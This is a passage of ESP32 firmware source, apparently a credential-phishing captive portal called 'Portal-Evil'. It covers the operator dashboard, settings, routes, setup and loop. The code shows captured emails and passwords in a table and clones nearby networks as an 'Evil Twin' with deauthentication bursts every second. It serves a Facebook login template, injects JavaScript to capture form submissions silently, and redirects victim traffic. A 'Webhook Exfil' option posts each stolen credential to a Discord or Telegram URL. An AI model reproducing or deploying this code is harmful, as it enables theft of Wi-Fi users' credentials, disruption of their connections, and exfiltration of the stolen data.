  h += "<div class=\"row\"><span class=\"l\">Lure SSID</span><span class=\"r\">" + attrEsc(twinActive ? twinSSID : cfgSsid) + "</span></div>";
  if (twinActive) h += "<div class=\"row\"><span class=\"l\">Evil Twin</span><span class=\"r on\">ch" + String((int)twinChannel) + " | " + String(twinDeauthCount) + " frames</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Template</span><span class=\"r\">" + String(PORTAL_TPL_NAMES[portalTemplate]) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Unique souls</span><span class=\"r\">" + String(uniqueEmails()) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Smart Portal</span><span class=\"r " + String(smartPortal ? "on" : "off") + "\">" + String(smartPortal ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">JS Inject</span><span class=\"r " + String(jsInject ? "on" : "off") + "\">" + String(jsInject ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Evil Redirect</span><span class=\"r " + String(evilRedirect ? "on" : "off") + "\">" + String(evilRedirect ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">STA Uplink</span><span class=\"r " + String(staConnected ? "on" : "off") + "\">" + String(staConnected ? "Connected" : "Disconnected") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">MAC Randomizer</span><span class=\"r " + String(macRandomize ? "on" : "off") + "\">" + String(macRandomize ? "ON" : "OFF") + "</span></div>";
  h += "</div>";

  // Recent captures
  h += "<div class=\"card\"><div class=\"sec\">&#128274; Recent Captures (" + String(storedCount) + ")</div>";
  if (storedCount == 0) {
    h += "<div class=\"empty\">No captures yet.</div>";
  } else {
    h += "<table><tr><th>#</th><th>Email / User</th><th>Password</th><th>Time</th></tr>";
    int show = min(storedCount, 20);
    for (int i = 0; i < show; i++) {
      Capture &c = captures[capIdx(i)];
      h += "<tr><td>" + String(storedCount - i) + "</td><td>" + attrEsc(c.email) +
           "</td><td><code>" + attrEsc(c.pass) + "</code></td><td>" + fmtUptime(c.ts) + "</td></tr>";
    }
    h += "</table>";
  }
  h += "</div>";

  // Wi-Fi scanner / Evil Twin
  h += "<div class=\"card\"><div class=\"sec\">&#128225; Wi-Fi Networks (" + String(networkCount) + ")</div>";
  if (networkCount > 0) {
    h += "<table><tr><th>SSID</th><th>BSSID</th><th>Ch</th><th>RSSI</th><th>Action</th></tr>";
    for (int i = 0; i < networkCount; i++) {
      String bssid = bytesToStr(networks[i].bssid, 6);
      h += "<tr><td>" + attrEsc(networks[i].ssid) + "</td><td style=\"font-size:11px\">" + bssid +
           "</td><td>" + String(networks[i].ch) + "</td><td>" + String(networks[i].rssi) + "</td><td>";
      if (twinActive && bytesToStr(twinBSSID, 6) == bssid) {
        h += "<form method=\"post\" action=\"/twin?action=stop\" style=\"display:inline\">"
             "<button class=\"btn danger\" style=\"padding:4px 10px;font-size:12px\">Stop Twin</button></form>";
      } else if (!twinActive) {
        h += "<form method=\"post\" action=\"/twin?action=start&idx=" + String(i) + "\" style=\"display:inline\">"
             "<button class=\"btn primary\" style=\"padding:4px 10px;font-size:12px\">Evil Twin</button></form>";
      }
      h += "</td></tr>";
    }
    h += "</table>";
  } else {
    h += "<div class=\"empty\">No networks scanned yet.</div>";
  }
  h += "<div class=\"bar\"><a class=\"btn\" href=\"/scan\">&#128270; Scan Now</a></div>";
  h += "</div>";

  // HTTP Log
  if (httpLogCount > 0) {
    h += "<div class=\"card\"><div class=\"sec\">&#128466; HTTP Log (last " + String(min(httpLogCount, 10)) + ")</div>";
    h += "<table><tr><th>Method</th><th>Host</th><th>URI</th><th>Time</th></tr>";
    int show = min(httpLogCount, 10);
    for (int i = 0; i < show; i++) {
      int idx = (httpLogNext - 1 - i + HTTPLOG_MAX * 2) % HTTPLOG_MAX;
      HttpLogEntry &e = httpLog[idx];
      h += "<tr><td>" + e.method + "</td><td>" + attrEsc(e.host) + "</td><td style=\"word-break:break-all;font-size:12px\">" +
           attrEsc(e.uri.substring(0, 60)) + "</td><td>" + fmtUptime(e.ts) + "</td></tr>";
    }
    h += "</table></div>";
  }

  // Actions
  h += "<div class=\"bar\">";
  h += "<a class=\"btn primary\" href=\"/settings\">&#9881; Settings</a>";
  h += "<a class=\"btn\" href=\"/export.csv\">&#128190; CSV</a>";
  h += "<a class=\"btn\" href=\"/export.json\">&#128190; JSON</a>";
  h += "<a class=\"btn danger\" href=\"/clear\" onclick=\"return confirm('Clear all captures?')\">&#128465; Clear</a>";
  h += "<a class=\"btn\" href=\"/ota\">&#11014; OTA</a>";
  h += "</div>";

  h += "</div></body></html>";
  return h;
}

// ---- Settings page ----

String opt(int val, int cur, const char* label) {
  return "<option value=\"" + String(val) + "\"" + (val == cur ? " selected" : "") + ">" + String(label) + "</option>";
}

String settingsPage(bool saved) {
  String h = "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1.0\">"
    "<title>" + attrEsc(cfgSsid) + " :: Settings</title><style>" + String(DASH_CSS) + "</style></head><body>";
  h += "<div class=\"top\"><h1>&#9881; Settings</h1><p>Portal-Evil &middot; ESP32-WROOM configuration</p></div>";
  h += "<div class=\"wrap\">";
  if (saved) h += "<div class=\"saved\">&#10003; Settings saved.</div>";
  h += "<form method=\"POST\" action=\"/settings\">";

  // Portal
  h += "<div class=\"card\"><div class=\"sec\">&#128225; Portal</div>";
  h += "<div class=\"frow\"><label>AP Name (SSID)</label><input type=\"text\" name=\"ssid\" maxlength=\"31\" value=\"" + attrEsc(cfgSsid) + "\"><p class=\"hint\">Changing this restarts the access point.</p></div>";
  h += "<div class=\"frow\"><label>Auto-refresh (seconds, 0=off)</label><input type=\"number\" name=\"refresh\" min=\"0\" max=\"120\" value=\"" + String(autoRefresh) + "\"></div>";
  h += "<div class=\"frow\"><label>Portal Template</label><select name=\"ptpl\">";
  for (int i = 0; i < PORTAL_TPL_COUNT; i++) h += opt(i, portalTemplate, PORTAL_TPL_NAMES[i]);
  h += "</select></div></div>";

  // Security
  h += "<div class=\"card\"><div class=\"sec\">&#128272; Security</div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"auth\" " + String(authOn ? "checked" : "") + "><span>Require login for dashboard</span></div>";
  h += "<div class=\"frow\"><label>Login user</label><input type=\"text\" name=\"auser\" maxlength=\"31\" value=\"" + attrEsc(adminUser) + "\"></div>";
  h += "<div class=\"frow\"><label>Login password</label><input type=\"password\" name=\"apass\" maxlength=\"31\" value=\"" + attrEsc(adminPass) + "\"></div>";
  h += "</div>";

  // Webhook
  h += "<div class=\"card\"><div class=\"sec\">&#128225; Webhook Exfil</div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"whon\" " + String(webhookOn ? "checked" : "") + "><span>Enable webhook<span class=\"sub\">POST each capture to a remote URL (requires STA uplink).</span></span></div>";
  h += "<div class=\"frow\"><label>Upstream Wi-Fi SSID</label><input type=\"text\" name=\"stassid\" maxlength=\"31\" value=\"" + attrEsc(staSSID) + "\"></div>";
  h += "<div class=\"frow\"><label>Upstream Wi-Fi Password</label><input type=\"password\" name=\"stapass\" maxlength=\"63\" value=\"" + attrEsc(staPass) + "\"></div>";
  h += "<div class=\"frow\"><label>Webhook URL</label><input type=\"text\" name=\"whurl\" maxlength=\"255\" value=\"" + attrEsc(webhookUrl) + "\"><p class=\"hint\">Discord: paste channel webhook URL. Telegram: https://api.telegram.org/bot&lt;TOKEN&gt;/sendMessage?chat_id=&lt;ID&gt;</p></div>";
  h += "<div class=\"row\"><span class=\"l\">STA Status</span><span class=\"r " + String(staConnected ? "on" : "off") + "\">" + String(staConnected ? "Connected" : "Not connected") + "</span></div>";
  h += "</div>";

  // Post-Connection
  h += "<div class=\"card\"><div class=\"sec\">&#127919; Post-Connection</div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"smartportal\" " + String(smartPortal ? "checked" : "") + "><span>Smart Portal<span class=\"sub\">Auto-detect victim's target domain and serve a matching template.</span></span></div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"jsinject\" " + String(jsInject ? "checked" : "") + "><span>JS Form Inject<span class=\"sub\">Silently capture all form submissions on portal pages.</span></span></div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"evilredir\" " + String(evilRedirect ? "checked" : "") + "><span>Evil Redirect<span class=\"sub\">302-redirect all victim HTTP to a custom URL.</span></span></div>";
  h += "<div class=\"frow\"><label>Redirect URL</label><input type=\"text\" name=\"redirurl\" maxlength=\"255\" value=\"" + attrEsc(redirectUrl) + "\"></div>";
  h += "</div>";

  // Hardware
  h += "<div class=\"card\"><div class=\"sec\">&#128268; Hardware</div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"led\" " + String(ledBlinkOn ? "checked" : "") + "><span>LED blink on capture</span></div>";
  h += "<div class=\"chk\"><input type=\"checkbox\" name=\"macrand\" " + String(macRandomize ? "checked" : "") + "><span>Randomize MAC on portal start</span></div>";
  h += "</div>";

  // Device status
  h += "<div class=\"card\"><div class=\"sec\">&#128202; Device Status</div>";
  h += "<div class=\"row\"><span class=\"l\">Free Heap</span><span class=\"r\">" + String(ESP.getFreeHeap() / 1024) + " KB</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Flash Used</span><span class=\"r\">" + String(SPIFFS.usedBytes() / 1024) + " / " + String(SPIFFS.totalBytes() / 1024) + " KB</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Lifetime Captures</span><span class=\"r\">" + String(capcount) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Board</span><span class=\"r\">ESP32-WROOM</span></div>";
  h += "</div>";

  h += "<div class=\"bar\"><button class=\"btn primary\" type=\"submit\">&#128190; Save</button>";
  h += "<a class=\"btn\" href=\"/admin\">Back</a></div>";
  h += "</form></div></body></html>";
  return h;
}

bool applySettings() {
  String newSsid = webServer.arg("ssid"); newSsid = newSsid.substring(0, 31);
  bool ssidChanged = (newSsid.length() > 0 && newSsid != cfgSsid);
  if (newSsid.length() > 0) cfgSsid = newSsid;
  autoRefresh    = (uint8_t)constrain(webServer.arg("refresh").toInt(), 0, 120);
  portalTemplate = (uint8_t)constrain(webServer.arg("ptpl").toInt(), 0, PORTAL_TPL_COUNT - 1);
  authOn         = webServer.hasArg("auth");
  ledBlinkOn     = webServer.hasArg("led");
  macRandomize   = webServer.hasArg("macrand");

  String u = webServer.arg("auser"); u = u.substring(0, 31);
  String p = webServer.arg("apass"); p = p.substring(0, 31);
  if (u.length() > 0) adminUser = u;
  adminPass = p;

  bool oldWhOn = webhookOn;
  String oldStaSSID = staSSID;
  webhookOn  = webServer.hasArg("whon");
  staSSID    = webServer.arg("stassid"); staSSID = staSSID.substring(0, 31);
  staPass    = webServer.arg("stapass"); staPass = staPass.substring(0, 63);
  webhookUrl = webServer.arg("whurl");   webhookUrl = webhookUrl.substring(0, 255);
  bool staChanged = (webhookOn != oldWhOn || staSSID != oldStaSSID);
  if (staChanged && portalStarted) {
    if (webhookOn && staSSID.length() > 0) staConnect();
    else staDisconnect();
  }

  smartPortal  = webServer.hasArg("smartportal");
  jsInject     = webServer.hasArg("jsinject");
  evilRedirect = webServer.hasArg("evilredir");
  String rurl  = webServer.arg("redirurl"); rurl = rurl.substring(0, 255);
  if (rurl.length() > 0) redirectUrl = rurl;

  saveSettings();
  return ssidChanged && portalStarted;
}

// ---- OTA page ----

String otaPage(const char* msg = nullptr) {
  String h = "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1.0\">"
    "<title>OTA Update</title><style>" + String(DASH_CSS) + "</style></head><body>"
    "<div class=\"top\"><h1>&#11014; OTA Update</h1><p>Flash new firmware over Wi-Fi</p></div>"
    "<div class=\"wrap\">";
  if (msg) h += "<div class=\"saved\">" + String(msg) + "</div>";
  h += "<div class=\"card\"><form method=\"POST\" action=\"/ota\" enctype=\"multipart/form-data\">"
    "<div class=\"frow\"><label>Firmware .bin file</label><input type=\"file\" name=\"firmware\" accept=\".bin\" style=\"color:var(--txt)\"></div>"
    "<p class=\"hint\">Upload the compiled .bin. The device reboots after a successful flash.</p>"
    "<div class=\"bar\"><button class=\"btn primary\" type=\"submit\">&#128640; Flash</button>"
    "<a class=\"btn\" href=\"/admin\">Back</a></div>"
    "</form></div></div></body></html>";
  return h;
}

// ---- API endpoint ----

void sendApiStatus() {
  String j = "{";
  j += "\"heap\":" + String(ESP.getFreeHeap());
  j += ",\"uptime_ms\":" + String(millis());
  j += ",\"clients\":" + String(WiFi.softAPgetStationNum());
  j += ",\"captures\":" + String(capcount);
  j += ",\"stored\":" + String(storedCount);
  j += ",\"unique\":" + String(uniqueEmails());
  j += ",\"ssid\":" + jsonStr(twinActive ? twinSSID : cfgSsid);
  j += ",\"twin\":" + String(twinActive ? "true" : "false");
  j += ",\"twin_deauth\":" + String(twinDeauthCount);
  j += ",\"sta\":" + String(staConnected ? "true" : "false");
  j += ",\"template\":" + jsonStr(String(PORTAL_TPL_NAMES[portalTemplate]));
  j += ",\"smart_portal\":" + String(smartPortal ? "true" : "false");
  j += ",\"js_inject\":" + String(jsInject ? "true" : "false");
  j += ",\"evil_redirect\":" + String(evilRedirect ? "true" : "false");
  j += ",\"mac_randomize\":" + String(macRandomize ? "true" : "false");
  j += "}";
  webServer.send(200, "application/json", j);
}

// ---- Route registration ----

void registerRoutes() {
  // Victim-facing
  webServer.on("/post", []() {
    webServer.send(HTTP_CODE, "text/html", posted());
  });

  webServer.on("/facebook", []() {
    webServer.send(HTTP_CODE, "text/html", tplFacebook());
  });

  // Operator-facing (auth-gated)
  webServer.on("/admin", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", dashboardPage());
  });

  webServer.on("/clear", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", clear());
  });

  webServer.on("/export.csv", []() {
    if (!requireAuth()) return;
    sendCsvExport();
  });

  webServer.on("/export.json", []() {
    if (!requireAuth()) return;
    sendJsonExport();
  });

  webServer.on("/settings", HTTP_GET, []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", settingsPage(false));
  });

  webServer.on("/settings", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool restartAp = applySettings();
    webServer.send(HTTP_CODE, "text/html", settingsPage(true));
    if (restartAp) {
      delay(200);
      WiFi.softAPdisconnect(true);
      WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
      WiFi.softAP(cfgSsid.c_str());
    }
  });

  // Wi-Fi scan
  webServer.on("/scan", []() {
    if (!requireAuth()) return;
    performScan();
    webServer.sendHeader("Location", "/admin");
    webServer.send(303, "text/plain", "");
  });

  // Evil Twin control
  webServer.on("/twin", HTTP_POST, []() {
    if (!requireAuth()) return;
    String action = webServer.arg("action");
    if (action == "start") {
      int idx = webServer.arg("idx").toInt();
      if (idx >= 0 && idx < networkCount) {
        twinSSID    = networks[idx].ssid;
        twinChannel = networks[idx].ch;
        memcpy(twinBSSID, networks[idx].bssid, 6);
        twinActive  = true;
        twinDeauthCount = 0;
        // Restart AP with the cloned SSID
        WiFi.softAPdisconnect(true);
        WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
        WiFi.softAP(twinSSID.c_str(), NULL, twinChannel);
        dnsServer.stop();
        dnsServer.start(DNS_PORT, "*", APIP);
        Serial.println("[TWIN] Started: " + twinSSID + " ch" + String(twinChannel));
      }
    } else if (action == "stop") {
      twinActive = false;
      WiFi.softAPdisconnect(true);
      WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
      WiFi.softAP(cfgSsid.c_str());
      dnsServer.stop();
      dnsServer.start(DNS_PORT, "*", APIP);
      Serial.println("[TWIN] Stopped, back to: " + cfgSsid);
    }
    webServer.sendHeader("Location", "/admin");
    webServer.send(303, "text/plain", "");
  });

  // OTA
  webServer.on("/ota", HTTP_GET, []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", otaPage());
  });
  webServer.on("/ota", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool ok = !Update.hasError();
    webServer.send(HTTP_CODE, "text/html",
      otaPage(ok ? "Firmware flashed! Rebooting in 3s..." : "Update failed. Check the .bin file."));
    if (ok) { delay(3000); ESP.restart(); }
  }, []() {
    if (authOn && !webServer.authenticate(adminUser.c_str(), adminPass.c_str())) return;
    HTTPUpload &up = webServer.upload();
    if (up.status == UPLOAD_FILE_START) Update.begin(UPDATE_SIZE_UNKNOWN);
    else if (up.status == UPLOAD_FILE_WRITE) Update.write(up.buf, up.currentSize);
    else if (up.status == UPLOAD_FILE_END) Update.end(true);
  });

  // API
  webServer.on("/api/status", []() {
    if (!requireAuth()) return;
    sendApiStatus();
  });

  // Catch-all: captive portal redirect
  webServer.onNotFound([]() {
    logHttpRequest();
    if (evilRedirect && redirectUrl.length() > 0) {
      String uri = webServer.uri();
      if (uri != "/admin" && uri != "/settings" && uri != "/api/status" && uri != "/post" &&
          uri != "/clear" && uri != "/scan" && uri != "/twin" && uri != "/ota" &&
          uri != "/export.csv" && uri != "/export.json") {
        webServer.sendHeader("Location", redirectUrl);
        webServer.send(302, "text/plain", "");
        return;
      }
    }
    webServer.send(HTTP_CODE, "text/html", portalIndex());
  });
}

// ---- Setup ----

void setup() {
  Serial.begin(115200);
  Serial.println("\n[*] Portal-Evil ESP32-WROOM starting...");

  ledInit();

  if (!SPIFFS.begin(true)) {
    Serial.println("[!] SPIFFS mount failed");
  }

  loadSettings();
  loadCapturesFromFlash();
  Serial.println("[*] Loaded " + String(storedCount) + " captures, lifetime: " + String(capcount));

  if (macRandomize) randomizeMAC();

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(cfgSsid.c_str());
  Serial.println("[*] AP started: " + cfgSsid + " @ " + APIP.toString());

  dnsServer.start(DNS_PORT, "*", APIP);

  registerRoutes();
  webServer.begin();
  portalStarted = true;

  if (webhookOn && staSSID.length() > 0) staConnect();

  performScan();
  bootTime = millis();
  lastScan = millis();

  Serial.println("[*] Ready. Dashboard: http://" + APIP.toString() + "/admin");
}

// ---- Loop ----

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();

  // LED blink handler
  if (blinkRemaining > 0 && millis() - lastBlink >= BLINK_INTERVAL) {
    blinkRemaining--;
    ledWrite(blinkRemaining % 2 == 1);
    lastBlink = millis();
  }

  // Evil Twin deauth burst every second
  if (twinActive && millis() - lastDeauth >= 1000) {
    sendDeauthBurst();
    lastDeauth = millis();
  }

  // Periodic network scan (every 30s)
  if (millis() - lastScan >= 30000) {
    performScan();
    lastScan = millis();
  }

  // STA uplink health check
  staCheck();

  // Lifetime counter persistence
  saveLifetime();
}
